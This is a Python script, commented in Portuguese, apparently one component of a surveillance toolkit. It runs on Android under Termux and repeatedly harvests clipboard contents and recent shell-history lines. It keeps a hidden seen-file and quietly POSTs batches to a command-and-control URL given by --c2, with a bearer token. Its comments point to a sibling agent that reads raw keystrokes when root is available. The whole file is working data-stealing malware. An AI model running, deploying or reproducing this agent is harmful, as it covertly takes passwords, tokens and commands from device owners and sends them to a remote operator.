#!/usr/bin/env python3
# agent_android.py — coleta no Android/Termux (sem root) por clipboard + historico de shell.
# Nao le tecla de outros apps (o Android bloqueia). Le o que o Termux ve:
#   - clipboard via `termux-clipboard-get` (precisa do app Termux:API)
#   - historico ~/.bash_history, ~/.zsh_history, ~/.ash_history
# Com root (su) da para usar agent_linux.py em /dev/input/event*.
# Uso: python3 agent_android.py --c2 http://host:8080/ingest --token X
import argparse
import json
import os
import queue
import subprocess
import threading
import time
import urllib.request

buf = queue.Queue()
SEEN_FILE = os.path.expanduser("~/.anon_android_seen")


def read_seen():
    try:
        with open(SEEN_FILE) as f:
            return set(json.load(f))
    except Exception:
        return set()


def save_seen(seen):
    try:
        with open(SEEN_FILE, "w") as f:
            json.dump(list(seen)[-2000:], f)
    except OSError:
        pass


def clipboard():
    for cmd in (["termux-clipboard-get"],):
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=8)
            if r.returncode == 0:
                return r.stdout
        except Exception:
            pass
    return ""


def histories():
    out = []
    for p in ("~/.bash_history", "~/.zsh_history", "~/.ash_history"):
        path = os.path.expanduser(p)
        try:
            with open(path, errors="replace") as f:
                out.append((p, f.readlines()[-50:]))
        except OSError:
            pass
    return out


def worker(c2, token, interval):
    while True:
        time.sleep(interval)
        batch = []
        while not buf.empty() and len(batch) < 500:
            batch.append(buf.get())
        if not batch or not c2:
            continue
        data = json.dumps(batch, ensure_ascii=False).encode("utf-8")
        req = urllib.request.Request(c2, data=data, method="POST")
        req.add_header("Content-Type", "application/json")
        req.add_header("Authorization", "Bearer " + token)
        try:
            urllib.request.urlopen(req, timeout=20).read()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default="")
    ap.add_argument("--token", default="")
    ap.add_argument("--interval", type=float, default=15.0)
    a = ap.parse_args()
    threading.Thread(target=worker, args=(a.c2, a.token, a.interval), daemon=True).start()
    seen = read_seen()
    while True:
        clip = clipboard()
        if clip and clip not in seen:
            seen.add(clip)
            buf.put({"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "app": "android",
                     "kind": "clipboard", "text": clip[:4000]})
        for p, lines in histories():
            for line in lines:
                line = line.strip()
                if line and (p + "|" + line) not in seen:
                    seen.add(p + "|" + line)
                    buf.put({"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "app": "android",
                             "kind": "shell", "src": p, "text": line[:4000]})
        save_seen(seen)
        time.sleep(2.0)


if __name__ == "__main__":
    main()
